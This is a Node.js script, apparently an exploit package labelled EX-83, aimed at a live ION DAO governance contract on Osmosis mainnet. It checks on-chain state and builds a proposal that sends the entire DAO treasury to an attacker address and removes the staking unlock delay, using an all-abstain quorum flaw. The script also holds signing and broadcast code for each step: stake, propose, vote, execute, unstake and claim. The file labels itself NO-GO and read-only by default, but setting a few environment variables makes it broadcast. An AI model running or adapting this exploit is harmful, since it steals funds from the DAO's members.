#!/usr/bin/env node
/*
 * EX-83 ION DAO (Osmosis osmosis-1) — guarded chain-native tx helper.
 *
 * Verdict: NO-GO (token acquisition impossible on DEX: total Osmosis uion reserves
 * 734.386434 ION < 738.614282 ION minimum + deposit; exit cap ~$669; nominal capital
 * > $500; 7-day vote lock). This package is READ-ONLY by default and NEVER broadcasts
 * unless invoked with `--broadcast <step>`, CONFIRM_BROADCAST=YES, and a mnemonic supplied
 * only via env (OSMOSIS_MNEMONIC). No key/mnemonic is stored in this repository.
 */
'use strict';

const crypto = require('crypto');
const { CosmWasmClient, SigningCosmWasmClient } = require('@cosmjs/cosmwasm-stargate');
const { DirectSecp256k1HdWallet } = require('@cosmjs/proto-signing');
const { toUtf8 } = require('@cosmjs/encoding');

const CHAIN_ID = 'osmosis-1';
const DAO = 'osmo1k8re7jwz6rnnwrktnejdwkwnncte7ek7gt29gvnl3sdrg9mtnqkse6nmqm';
const STAKE = 'osmo1yg8930mj8pk288lmkjex0qz85mj8wgtns5uzwyn2hs25pwdnw42sf745wc';
const CODE_DAO = 1900;
const CODE_STAKE = 2;
const HASH_DAO = '37bb98453ddf9495c2cdf9a2667d515164ef9e09b15385921eaba9270d148f3e';
const HASH_STAKE = '9306b0ce4aa88ab4e0750bbc42226231c423b8d36ca14da752343a873dbc749a';
const DENOM = 'uion';
const OSMO = 'uosmo';
const DEPOSIT = 500000n; // proposal_deposit live
const EXPECTED_THRESHOLD = '0.5';
const EXPECTED_QUORUM = '0.3';
const EXPECTED_VETO = '0.3';
const EXPECTED_VOTING_PERIOD_S = 604800;
const EXPECTED_CUTOFF = 66198261;

const RPC_URL = process.env.OSMOSIS_RPC_URL || 'https://osmosis-rpc.publicnode.com';
const LCD_URL = (process.env.OSMOSIS_LCD_URL || 'https://osmosis-rest.publicnode.com').replace(/\/$/, '');
const FEE_UOSMO = BigInt(process.env.OSMOSIS_FEE_UOSMO || '30000'); // 0.03 OSMO, >= min gas price for 600k
const GAS_LIMIT = BigInt(process.env.OSMOSIS_GAS_LIMIT || '600000');
const VOTE_OPTION = (process.env.VOTE_OPTION || 'abstain').toLowerCase();
const PROPOSAL_ID_ENV = process.env.PROPOSAL_ID;
const UPDATE_INNER_B64 = Buffer.from(JSON.stringify({ update_config: { admin: null, duration: null } })).toString('base64');

function usage() {
  console.log(`Usage:
  NODE_PATH=/tmp/ex83-tx/node_modules node tx.cjs preflight
  NODE_PATH=/tmp/ex83-tx/node_modules node tx.cjs plan
  NODE_PATH=/tmp/ex83-tx/node_modules node tx.cjs --dry-run
  NODE_PATH=/tmp/ex83-tx/node_modules node tx.cjs %7Bstake|propose|vote|execute|claim_deposit|unstake|claim%7D   # DRY-RUN unless --broadcast
  NODE_PATH=/tmp/ex83-tx/node_modules node tx.cjs --broadcast <step>       # requires CONFIRM_BROADCAST=YES (+ override for NO-GO)
  NODE_PATH=/tmp/ex83-tx/node_modules node tx.cjs simulate <step>          # needs OSMOSIS_MNEMONIC + funded account

Env names (never commit values):
  OSMOSIS_RPC_URL        Tendermint RPC URL (default ${RPC_URL})
  OSMOSIS_LCD_URL        REST/LCD URL (default ${LCD_URL})
  OSMOSIS_MNEMONIC       Cosmos mnemonic; required only for --broadcast / simulate (never printed)
  OSMOSIS_ADDRESS        Optional sender osmo1... address for read-only balance checks
  STAKE_UION             uion to stake (default live minimum ceil(3*S/7)); must be >= live minimum
  PROPOSAL_ID            Proposal id (required on --broadcast for vote/execute/claim_deposit/unstake)
  VOTE_OPTION            abstain (default, demonstrates zero-opinion bug) or yes
  OSMOSIS_FEE_UOSMO      Fee in uosmo (default ${FEE_UOSMO})
  OSMOSIS_GAS_LIMIT      Gas limit (default ${GAS_LIMIT})
  CONFIRM_BROADCAST      Must equal YES for --broadcast
  CONFIRM_NO_GO_OVERRIDE Must equal YES for --broadcast while NO-GO conditions hold
`);
}

function b64(s) { return Buffer.from(s).toString('base64'); }
function requireEnvGate(liquidityOk, senderOk, senderErr) {
  if (process.env.CONFIRM_BROADCAST !== 'YES') throw new Error('Refusing broadcast: set CONFIRM_BROADCAST=YES');
  if (!senderOk) throw new Error(`Refusing broadcast: ${senderErr}`);
  if (!liquidityOk && process.env.CONFIRM_NO_GO_OVERRIDE !== 'YES') {
    throw new Error('Refusing broadcast: NO-GO liquidity cap (DEX uion reserves < required). Set CONFIRM_NO_GO_OVERRIDE=YES only after verified OTC acquisition of all required ION.');
  }
  if (liquidityOk && process.env.CONFIRM_NO_GO_OVERRIDE !== 'YES') {
    // still require explicit override for this known NO-GO package
    throw new Error('Refusing broadcast: EX-83 is a NO-GO package; set CONFIRM_NO_GO_OVERRIDE=YES to acknowledge.');
  }
}

async function lcdGet(path) {
  const r = await fetch(`${LCD_URL}${path}`, { signal: AbortSignal.timeout(45000) });
  if (!r.ok) throw new Error(`LCD ${path} HTTP ${r.status}`);
  return r.json();
}
async function lcdSmart(contract, msg) {
  return lcdGet(`/cosmwasm/wasm/v1/contract/${contract}/smart/${encodeURIComponent(b64(JSON.stringify(msg)))}`);
}
async function codeHashCheck(codeId, expectedHex) {
  const j = await lcdGet(`/cosmwasm/wasm/v1/code/${codeId}`);
  if (!j.data) throw new Error(`code ${codeId} response missing data`);
  const wasm = Buffer.from(j.data, 'base64');
  const h = crypto.createHash('sha256').update(wasm).digest('hex');
  const dataHash = String(j.code_info && j.code_info.data_hash || '').toLowerCase();
  return { codeId, dataHash, sha256: h, bytes: wasm.length, match: h === expectedHex.toLowerCase() && dataHash === expectedHex.toLowerCase() };
}

async function scanLiquidity() {
  let totalUion = 0n; let poolsWithUion = 0; let gammPages = 0, clPages = 0;
  // GAMM pagination
  let nk = null; const gamm = [];
  for (let i = 0; i < 20; i++) {
    const u = `/osmosis/gamm/v1beta1/pools?pagination.limit=1000` + (nk ? `&pagination.key=${encodeURIComponent(nk)}` : '');
    const d = await lcdGet(u); gamm.push(...(d.pools || [])); gammPages++;
    nk = d.pagination && d.pagination.next_key; if (!nk) break;
  }
  for (const p of gamm) {
    const assets = p.pool_assets || p.pool_liquidity || [];
    let has = false;
    for (const a of assets) {
      const tok = a.token || a;
      if (tok.denom === 'uion') { totalUion += BigInt(tok.amount); has = true; }
    }
    if (has) poolsWithUion++;
  }
  // CL pagination
  nk = null; const cl = [];
  for (let i = 0; i < 20; i++) {
    const u = `/osmosis/concentratedliquidity/v1beta1/pools?pagination.limit=1000` + (nk ? `&pagination.key=${encodeURIComponent(nk)}` : '');
    const d = await lcdGet(u); cl.push(...(d.pools || [])); clPages++;
    nk = d.pagination && d.pagination.next_key; if (!nk) break;
  }
  for (const p of cl) {
    if (p.token0 === 'uion' || p.token1 === 'uion') {
      const b = await lcdGet(`/cosmos/bank/v1beta1/balances/${p.address}`);
      for (const x of (b.balances || [])) if (x.denom === 'uion') { totalUion += BigInt(x.amount); }
      poolsWithUion++;
    }
  }
  return { totalUion, poolsWithUion, gammPools: gamm.length, clPools: cl.length, gammPages, clPages };
}

async function readState(client) {
  const chainId = await client.getChainId();
  const height = await client.getHeight();
  const block = await client.getBlock(height);
  const node = await lcdGet('/cosmos/base/tendermint/v1beta1/node_info');
  const lcdNet = node.default_node_info && node.default_node_info.network;
  const [daoInfo, stakeInfo, cfg, count, tokenBal, daoBank, stakeCfg, totalVal, totalPower, pauseRaw] = await Promise.all([
    client.getContract(DAO),
    client.getContract(STAKE),
    client.queryContractSmart(DAO, { get_config: {} }),
    client.queryContractSmart(DAO, { proposal_count: {} }),
    client.queryContractSmart(DAO, { token_balances: { limit: 30 } }),
    client.getBalance(DAO, DENOM),
    client.queryContractSmart(STAKE, { get_config: {} }),
    client.queryContractSmart(STAKE, { total_value: {} }),
    client.queryContractSmart(STAKE, { total_power_at_height: { height: null } }),
    lcdGet(`/cosmwasm/wasm/v1/contract/${DAO}/raw/${encodeURIComponent(b64('dao_paused'))}`).catch((e) => ({ error: e.message })),
  ]);
  const S = BigInt(totalPower.power);
  const BALANCE = BigInt(totalVal.total);
  const minStake = (3n * S + 6n) / 7n; // ceil(3S/7)
  const deposit = BigInt(cfg.config.proposal_deposit);
  const requiredTotal = minStake + deposit;
  const lastProp = count > 0 ? await client.queryContractSmart(DAO, { proposal: { proposal_id: count } }) : null;
  return {
    chainId, height: Number(height), block, lcdNet, daoInfo, stakeInfo, cfg: cfg.config,
    stakingContract: cfg.staking_contract, govToken: cfg.gov_token, cutoff: cfg.legacy_deposit_claim_cutoff_height,
    proposalCount: Number(count), lastProposal: lastProp, tokenBalances: tokenBal.balances, daoUion: BigInt(daoBank.amount),
    stakeCfg, totalVal: BALANCE, totalPower: S, minStake, deposit, requiredTotal, pauseRaw,
  };
}

async function preflight(client, opts = {}) {
  const s = await readState(client);
  const [chkDao, chkStake, liq] = await Promise.all([
    codeHashCheck(CODE_DAO, HASH_DAO),
    codeHashCheck(CODE_STAKE, HASH_STAKE),
    scanLiquidity(),
  ]);
  if (s.chainId !== CHAIN_ID) throw new Error(`Wrong RPC chain id ${s.chainId}; expected ${CHAIN_ID}`);
  if (s.lcdNet !== CHAIN_ID) throw new Error(`Wrong LCD network ${s.lcdNet}; expected ${CHAIN_ID}`);
  if ((s.block.header.chainId || s.block.header.chain_id) !== CHAIN_ID) throw new Error(`Wrong block header chain id ${s.block.header.chainId || s.block.header.chain_id}`);
  if (String(s.daoInfo.codeId) !== String(CODE_DAO)) throw new Error(`DAO code_id ${s.daoInfo.codeId} != ${CODE_DAO}`);
  if (String(s.stakeInfo.codeId) !== String(CODE_STAKE)) throw new Error(`Stake code_id ${s.stakeInfo.codeId} != ${CODE_STAKE}`);
  if ((s.daoInfo.admin || '') !== '') throw new Error(`DAO admin changed: ${s.daoInfo.admin}`);
  if (s.stakeInfo.admin !== DAO) throw new Error(`Stake admin changed: ${s.stakeInfo.admin}`);
  if (!chkDao.match) throw new Error('DAO code hash mismatch (upgraded/changed)');
  if (!chkStake.match) throw new Error('Stake code hash mismatch (upgraded/changed)');
  if (s.pauseRaw && s.pauseRaw.data !== null && s.pauseRaw.data !== undefined) throw new Error(`DAO_PAUSED storage is set: ${JSON.stringify(s.pauseRaw.data)}`);
  if (s.cfg.threshold.threshold !== EXPECTED_THRESHOLD || s.cfg.threshold.quorum !== EXPECTED_QUORUM || s.cfg.threshold.veto_threshold !== EXPECTED_VETO) throw new Error('DAO threshold/quorum/veto changed');
  if (!s.cfg.voting_period || Number(s.cfg.voting_period.time) !== EXPECTED_VOTING_PERIOD_S) throw new Error(`voting_period changed: ${JSON.stringify(s.cfg.voting_period)}`);
  if (s.govToken !== DENOM) throw new Error(`gov_token changed: ${s.govToken}`);
  if (s.stakingContract !== STAKE) throw new Error(`staking_contract changed: ${s.stakingContract}`);
  if (s.cutoff !== EXPECTED_CUTOFF) throw new Error(`legacy cutoff changed: ${s.cutoff}`);
  if (s.cutoff >= s.height) throw new Error('legacy_deposit_claim_cutoff_height >= current height; propose would be rejected');
  if (s.deposit !== DEPOSIT) throw new Error(`proposal_deposit changed: ${s.deposit}`);
  if (s.daoUion === 0n) throw new Error('DAO uion treasury is zero (already drained)');
  if (s.stakeCfg.denom !== DENOM) throw new Error(`stake denom changed: ${s.stakeCfg.denom}`);
  if (s.stakeCfg.admin !== DAO) throw new Error('stake admin is not DAO; update_config bypass unavailable');
  if (s.totalVal !== s.totalPower) throw new Error(`stake share ratio changed: total_value=${s.totalVal} total_power=${s.totalPower}; preflight needs review`);
  if (s.lastProposal && ['open', 'passed'].includes(s.lastProposal.status)) throw new Error(`latest proposal ${s.proposalCount} is ${s.lastProposal.status}; review governance state before proceeding`);

  const stakeUionEnv = process.env.STAKE_UION ? BigInt(process.env.STAKE_UION) : s.minStake;
  if (stakeUionEnv < s.minStake) throw new Error(`STAKE_UION ${stakeUionEnv} < live minimum ${s.minStake}`);
  const sender = await getSenderAddress();
  let senderUion = null, senderOsmo = null, senderOk = true, senderMsg = '';
  if (sender) {
    senderUion = BigInt((await client.getBalance(sender, DENOM)).amount);
    senderOsmo = BigInt((await client.getBalance(sender, OSMO)).amount);
    const needUion = stakeUionEnv + s.deposit;
    if (senderUion < needUion) { senderOk = false; senderMsg = `sender ${sender} uion ${senderUion} < needed ${needUion}`; }
    if (senderOsmo < FEE_UOSMO * 8n) { senderOk = false; senderMsg = (senderMsg ? senderMsg + '; ' : '') + `sender OSMO ${senderOsmo} < recommended ${FEE_UOSMO * 8n} for fees`; }
  } else { senderOk = false; senderMsg = 'OSMOSIS_ADDRESS / OSMOSIS_MNEMONIC not set'; }
  const liqSufficientForStake = liq.totalUion >= s.minStake;
  const liqSufficientForAll = liq.totalUion >= s.requiredTotal;

  console.log('=== EX-83 ION DAO preflight ===');
  console.log(JSON.stringify({
    chain_id: s.chainId, lcd_network: s.lcdNet, height: s.height, block_time: s.block.header.time, block_hash: s.block.header.hash || null,
    dao: DAO, stake: STAKE, code_id_dao: s.daoInfo.codeId, code_id_stake: s.stakeInfo.codeId,
    code_hash_dao_live: chkDao.sha256, code_hash_dao_expected: HASH_DAO, code_hash_dao_match: chkDao.match, code_dao_bytes: chkDao.bytes,
    code_hash_stake_live: chkStake.sha256, code_hash_stake_expected: HASH_STAKE, code_hash_stake_match: chkStake.match, code_stake_bytes: chkStake.bytes,
    dao_admin: s.daoInfo.admin || '', stake_admin: s.stakeCfg.admin, dao_paused_raw: s.pauseRaw && s.pauseRaw.data !== undefined ? s.pauseRaw.data : null,
    gov_token: s.govToken, threshold: s.cfg.threshold, voting_period: s.cfg.voting_period, proposal_deposit_uion: s.deposit.toString(),
    legacy_deposit_claim_cutoff_height: s.cutoff, proposal_count: s.proposalCount, last_proposal_status: s.lastProposal ? s.lastProposal.status : null,
    dao_uion_balance: s.daoUion.toString(), dao_token_balances: s.tokenBalances,
    stake_total_value_uion: s.totalVal.toString(), stake_total_power_uion: s.totalPower.toString(), stake_unstaking_duration: s.stakeCfg.unstaking_duration,
    min_stake_uion: s.minStake.toString(), min_stake_ion: Number(s.minStake) / 1e6,
    deposit_uion: s.deposit.toString(), required_total_uion: s.requiredTotal.toString(), required_total_ion: Number(s.requiredTotal) / 1e6,
    stake_uion_planned: stakeUionEnv.toString(),
    dex_uion_reserves_raw: liq.totalUion.toString(), dex_uion_reserves_ion: Number(liq.totalUion) / 1e6,
    dex_uion_pools: liq.poolsWithUion, gamm_pools: liq.gammPools, cl_pools: liq.clPools,
    liquidity_sufficient_for_min_stake: liqSufficientForStake, liquidity_sufficient_for_stake_plus_deposit: liqSufficientForAll,
    sender: sender || null, sender_uion: senderUion === null ? null : senderUion.toString(), sender_osmo: senderOsmo === null ? null : senderOsmo.toString(),
    sender_ok: senderOk, fee_uosmo: FEE_UOSMO.toString(), gas_limit: GAS_LIMIT.toString(),
    no_go: !liqSufficientForAll,
  }, null, 1));
  if (!liqSufficientForStake) {
    console.log(`NO_GO_WARNING: live DEX uion reserves ${Number(liq.totalUion) / 1e6} ION < minimum stake ${Number(s.minStake) / 1e6} ION; acquisition via Osmosis DEX is impossible. Broadcast requires CONFIRM_NO_GO_OVERRIDE=YES (only after verified OTC acquisition).`);
  }
  return { ...s, stakeUionPlanned: stakeUionEnv, liq, sender, senderUion, senderOsmo, senderOk, senderMsg, liqSufficientForStake, liqSufficientForAll };
}

async function getSenderAddress() {
  if (process.env.OSMOSIS_ADDRESS) return process.env.OSMOSIS_ADDRESS;
  if (process.env.OSMOSIS_MNEMONIC) {
    const w = await DirectSecp256k1HdWallet.fromMnemonic(process.env.OSMOSIS_MNEMONIC, { prefix: 'osmo' });
    const [a] = await w.getAccounts();
    return a.address;
  }
  return null;
}
async function buildSigner() {
  const mnemonic = process.env.OSMOSIS_MNEMONIC;
  if (!mnemonic) throw new Error('OSMOSIS_MNEMONIC not set');
  const prefix = process.env.OSMOSIS_ADDRESS_PREFIX || 'osmo';
  const wallet = await DirectSecp256k1HdWallet.fromMnemonic(mnemonic, { prefix });
  const [account] = await wallet.getAccounts();
  const client = await SigningCosmWasmClient.connectWithSigner(RPC_URL, wallet);
  return { client, sender: account.address };
}
function proposalIdFromResult(res, fallback) {
  try {
    for (const ev of (res.logs || [])) for (const attr of (ev.events || [])) {
      if (attr.type === 'wasm' || attr.type === 'execute') {
        const a = (attr.attributes || []).find((x) => x.key === 'proposal_id');
        if (a) return Number(a.value);
      }
    }
  } catch (_) {}
  return fallback;
}
function proposalIdFor(s) {
  if (PROPOSAL_ID_ENV) {
    const id = Number(PROPOSAL_ID_ENV);
    if (!Number.isInteger(id) || id <= 0) throw new Error(`Invalid PROPOSAL_ID ${PROPOSAL_ID_ENV}`);
    return id;
  }
  return s.proposalCount + 1; // expected next id until propose lands
}
function buildMessages(s, sender) {
  const to = sender || '<ATTACKER_OSMO_ADDRESS>';
  const drain = { bank: { send: { to_address: to, amount: [{ denom: DENOM, amount: s.daoUion.toString() }] } } };
  const update = { wasm: { execute: { contract_addr: STAKE, msg: UPDATE_INNER_B64, funds: [] } } };
  const id = proposalIdFor(s);
  const msgs = {
    stake: { contract: STAKE, msg: { stake: {} }, funds: [{ denom: DENOM, amount: s.stakeUionPlanned.toString() }] },
    propose: {
      contract: DAO,
      msg: {
        propose: {
          title: 'ION DAO treasury transfer',
          link: '',
          description: 'EX-83 all-abstain quorum test / treasury transfer + remove unstake delay',
          msgs: [drain, update],
        },
      },
      funds: [{ denom: DENOM, amount: s.deposit.toString() }],
    },
    vote: { contract: DAO, msg: { vote: { proposal_id: id, vote: VOTE_OPTION } }, funds: [] },
    execute: { contract: DAO, msg: { execute: { proposal_id: id } }, funds: [] },
    claim_deposit: { contract: DAO, msg: { claim_deposit: { proposal_id: id } }, funds: [] },
    unstake: { contract: STAKE, msg: { unstake: { amount: s.stakeUionPlanned.toString() } }, funds: [] },
    claim: { contract: STAKE, msg: { claim: {} }, funds: [] },
  };
  return { messages: msgs, proposalId: id };
}
function printPlan(s, sender) {
  const { messages, proposalId } = buildMessages(s, sender);
  const now = new Date(s.block.header.time);
  const executeEarliest = new Date(now.getTime() + EXPECTED_VOTING_PERIOD_S * 1000).toISOString();
  const exitCapUsd = 668.97;
  const nominalTreasuryUsd = Number(s.daoUion) / 1e6 * 3.567802896174644;
  console.log('=== EX-83 ION DAO plan (read-only) ===');
  console.log(JSON.stringify({
    chain_id: s.chainId, height: s.height, block_time: s.block.header.time, dao: DAO, stake: STAKE,
    proposal_id_expected: proposalId,
    attacker: sender || '<OSMOSIS_ADDRESS or OSMOSIS_MNEMONIC required to fill address>',
    stake_uion: s.stakeUionPlanned.toString(), deposit_uion: s.deposit.toString(), total_required_uion_ion: Number(s.stakeUionPlanned + s.deposit) / 1e6,
    treasury_uion_to_drain: s.daoUion.toString(), treasury_ion: Number(s.daoUion) / 1e6,
    treasury_nominal_usd_defillama: nominalTreasuryUsd, live_liquidity_capped_exit_usd: exitCapUsd,
    dex_uion_reserves_ion: Number(s.liq.totalUion) / 1e6, min_stake_ion: Number(s.minStake) / 1e6,
    acquisition_possible_on_dex: s.liq.totalUion >= s.requiredTotal,
    vote_option: VOTE_OPTION, voting_period_s: EXPECTED_VOTING_PERIOD_S,
    earliest_execute_utc: executeEarliest,
    lock_note: 'Proposal includes stake update_config(admin=null,duration=null); after execute, Unstake returns principal immediately. Best lock = 7-day voting period; without update message it is 14 days.',
    messages, unsigned_fee: { denom: OSMO, amount: FEE_UOSMO.toString(), gas: GAS_LIMIT.toString() },
    broadcast_requires: '--broadcast <step> + CONFIRM_BROADCAST=YES + CONFIRM_NO_GO_OVERRIDE=YES + OSMOSIS_MNEMONIC',
    no_go_warning: 'EX-83 NO-GO: required 738.614282 ION > total Osmosis uion pool reserves 734.386434 ION; exit liquidity ~$669 vs nominal >$2,635.',
  }, null, 1));
}

async function queryStepPreconditions(client, step, s) {
  const id = proposalIdFor(s);
  if (step === 'vote') {
    const p = await client.queryContractSmart(DAO, { proposal: { proposal_id: id } });
    console.log(`PROPOSAL_${id}_STATUS=${p.status} votes=${JSON.stringify(p.votes)} total_weight=${p.total_weight} vote_ends_at=${JSON.stringify(p.vote_ends_at)}`);
    if (p.status !== 'open') throw new Error(`Proposal ${id} is not open (status=${p.status})`);
  } else if (step === 'execute') {
    const p = await client.queryContractSmart(DAO, { proposal: { proposal_id: id } });
    console.log(`PROPOSAL_${id}_STATUS=${p.status} votes=${JSON.stringify(p.votes)} total_weight=${p.total_weight} vote_ends_at=${JSON.stringify(p.vote_ends_at)}`);
    if (p.status !== 'passed') throw new Error(`Proposal ${id} is not passed (status=${p.status}); wait for vote_ends_at and pass condition`);
  } else if (step === 'claim_deposit') {
    const p = await client.queryContractSmart(DAO, { proposal: { proposal_id: id } });
    console.log(`PROPOSAL_${id}_STATUS=${p.status} deposit_claimable=${p.deposit_claimable} total_deposit=${p.total_deposit}`);
    if (!p.deposit_claimable) throw new Error(`Proposal ${id} deposit is not claimable yet (execute it first)`);
  } else if (step === 'unstake') {
    const cfg = await client.queryContractSmart(STAKE, { get_config: {} });
    console.log(`STAKE_CONFIG=${JSON.stringify(cfg)}`);
    if (cfg.unstaking_duration !== null) {
      console.log('WARNING: unstaking_duration is not null; Unstake will create a 14-day claim. Include update_config in the passed proposal or use claim after maturity.');
    }
  }
}

async function main() {
  const argv = process.argv.slice(2);
  const broadcast = argv.includes('--broadcast');
  const simulate = argv.includes('--simulate') || argv[0] === 'simulate';
  const cmdRaw = argv.find((x) => !x.startsWith('--') && x !== 'simulate');
  const cmd = argv.includes('--dry-run') && !cmdRaw ? 'dryrun' : (cmdRaw || (argv.length ? 'help' : 'help'));
  if (cmd === 'help' || !argv.length) { usage(); return; }
  const client = await CosmWasmClient.connect(RPC_URL);
  if (cmd === 'preflight') { await preflight(client); return; }
  if (cmd === 'plan' || cmd === 'dryrun' || cmd === '--dry-run') {
    const s = await preflight(client);
    printPlan(s, s.sender);
    if (process.env.OSMOSIS_MNEMONIC) {
      try {
        const { client: sc, sender } = await buildSigner();
        const { messages } = buildMessages(s, sender);
        const enc = { typeUrl: '/cosmwasm.wasm.v1.MsgExecuteContract', value: { sender, contract: messages.stake.contract, msg: toUtf8(JSON.stringify(messages.stake.msg)), funds: messages.stake.funds } };
        const gas = await sc.simulate(sender, [enc], 'EX-83 dry-run stake');
        console.log(`SIMULATE_STAKE_GAS=${gas} (read-only; no broadcast)`);
      } catch (e) { console.log(`SIMULATE_SKIPPED=${e.message} (read-only; no broadcast)`); }
    } else {
      console.log('SIMULATE_SKIPPED: OSMOSIS_MNEMONIC not set (read-only dry-run plan only; no broadcast)');
    }
    return;
  }
  const steps = ['stake', 'propose', 'vote', 'execute', 'claim_deposit', 'unstake', 'claim'];
  if (!steps.includes(cmd)) { usage(); throw new Error(`Unknown command ${cmd}`); }
  const s = await preflight(client);
  const sender = s.sender;
  const { messages, proposalId } = buildMessages(s, sender);
  const picked = messages[cmd];
  console.log('PLANNED_TX', JSON.stringify({ step: cmd, sender: sender || null, proposal_id: proposalId, message: picked, fee: { denom: OSMO, amount: FEE_UOSMO.toString(), gas: GAS_LIMIT.toString() } }, null, 1));

  if (simulate) {
    const { client: sc, sender: signer } = await buildSigner();
    if (!senderOk(s, signer)) throw new Error(`sender ${signer} preflight balance issue: ${s.senderMsg}`);
    const enc = { typeUrl: '/cosmwasm.wasm.v1.MsgExecuteContract', value: { sender: signer, contract: picked.contract, msg: toUtf8(JSON.stringify(picked.msg)), funds: picked.funds } };
    const gas = await sc.simulate(signer, [enc], `EX-83 simulate ${cmd}`);
    console.log(`SIMULATE_${cmd.toUpperCase()}_GAS=${gas} (read-only; no broadcast)`);
    return;
  }
  if (!broadcast) {
    if (['vote', 'execute', 'claim_deposit'].includes(cmd)) await queryStepPreconditions(client, cmd, s).catch((e) => console.log(`PRECONDITION_NOTE=${e.message}`));
    if (cmd === 'unstake') await queryStepPreconditions(client, cmd, s).catch((e) => console.log(`PRECONDITION_NOTE=${e.message}`));
    console.log('DRY-RUN ONLY: no broadcast. Add --broadcast <step> with CONFIRM_BROADCAST=YES + CONFIRM_NO_GO_OVERRIDE=YES + OSMOSIS_MNEMONIC.');
    return;
  }
  requireEnvGate(s.liqSufficientForAll, senderOk(s, sender), s.senderMsg);
  const { client: sc, sender: signer } = await buildSigner();
  if (signer !== sender && sender) console.log(`WARNING: signing address ${signer} differs from OSMOSIS_ADDRESS ${sender}; using signer.`);
  const fresh = await preflight(client);
  const senderUion = BigInt((await client.getBalance(signer, DENOM)).amount);
  const senderOsmo = BigInt((await client.getBalance(signer, OSMO)).amount);
  if (cmd === 'stake' && senderUion < fresh.stakeUionPlanned + fresh.deposit) throw new Error(`Insufficient uion for stake+deposit: have ${senderUion}, need ${fresh.stakeUionPlanned + fresh.deposit}`);
  if (senderOsmo < FEE_UOSMO) throw new Error(`Insufficient uosmo for fee: have ${senderOsmo}, need ${FEE_UOSMO}`);
  if (['vote', 'execute', 'claim_deposit'].includes(cmd)) await queryStepPreconditions(client, cmd, fresh);
  if (cmd === 'vote' && fresh.sender && PROPOSAL_ID_ENV == null) throw new Error('Set PROPOSAL_ID for broadcast vote');
  if (['execute', 'claim_deposit'].includes(cmd) && PROPOSAL_ID_ENV == null) throw new Error(`Set PROPOSAL_ID for broadcast ${cmd}`);
  const messageToSend = buildMessages(fresh, signer).messages[cmd];
  const fee = { amount: [{ denom: OSMO, amount: FEE_UOSMO.toString() }], gas: GAS_LIMIT.toString() };
  const res = await sc.execute(signer, messageToSend.contract, messageToSend.msg, fee, `EX-83 ${cmd}`, messageToSend.funds);
  console.log('BROADCAST_RESULT', JSON.stringify({ step: cmd, txhash: res.transactionHash, height: res.height, gasUsed: res.gasUsed, gasWanted: res.gasWanted, proposal_id_hint: proposalIdFromResult(res, proposalId) }));
  if (cmd === 'propose') console.log(`NEXT_PROPOSAL_ID=${proposalIdFromResult(res, proposalId)}`);
}
function senderOk(s, signer) { return !!signer && (s.sender === signer ? s.senderOk : true); }

main().catch((e) => { console.error('ABORT:', e.message); process.exit(1); });
